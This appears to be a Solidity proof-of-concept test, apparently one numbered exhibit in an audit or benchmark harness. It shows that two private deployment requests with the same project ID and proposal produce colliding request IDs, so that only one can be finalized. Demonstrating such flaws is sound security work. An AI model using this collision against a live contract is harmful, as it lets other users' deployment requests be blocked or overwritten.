// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF01);
    address constant WORKER1 = address(0x111101);
    address constant WORKER2 = address(0x222201);
    address constant ATTACKER = address(0xA77AC401);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        string memory proposal = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        vm.startPrank(VICTIM);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(projectId, proposal, WORKER1, url1);
        // Second request: same projectId + same base64Proposal, different worker and serverURL.
        // If the hardcoded index 0 caused a collision, this would overwrite req1.
        bytes32 req2 = blueprint.createProjectIDAndPrivateDeploymentRequest(projectId, proposal, WORKER2, url2);
        vm.stopPrank();

        // Harmful outcome: the two request IDs collide and only one can be finalized.
        assertTrue(req1 == req2, "requests did not collide");

        vm.prank(WORKER1);
        blueprint.submitProofOfDeployment(projectId, req1, "proof1");
        vm.prank(WORKER2);
        blueprint.submitProofOfDeployment(projectId, req2, "proof2");
    }
}
